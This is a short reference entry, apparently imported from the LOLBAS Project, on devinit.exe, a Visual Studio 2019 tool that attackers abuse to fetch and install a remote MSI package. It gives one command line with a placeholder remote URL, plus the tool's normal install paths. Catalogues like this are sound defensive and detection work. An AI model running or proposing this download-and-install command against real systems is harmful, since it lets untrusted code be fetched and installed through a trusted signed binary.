---
title: "Devinit.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Devinit.exe

Visual Studio 2019 tool

## How attackers use it
- **Execute** (T1218.007): Downloads an MSI file to C:\Windows\Installer and then installs it.
  `devinit.exe run -t msi-install -i {REMOTEURL:.msi}`

## Normal locations
- `C:\Program Files\Microsoft Visual Studio\<version>\Community\Common7\Tools\devinit\devinit.exe`
- `C:\Program Files (x86)\Microsoft Visual Studio\<version>\Community\Common7\Tools\devinit\devinit.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
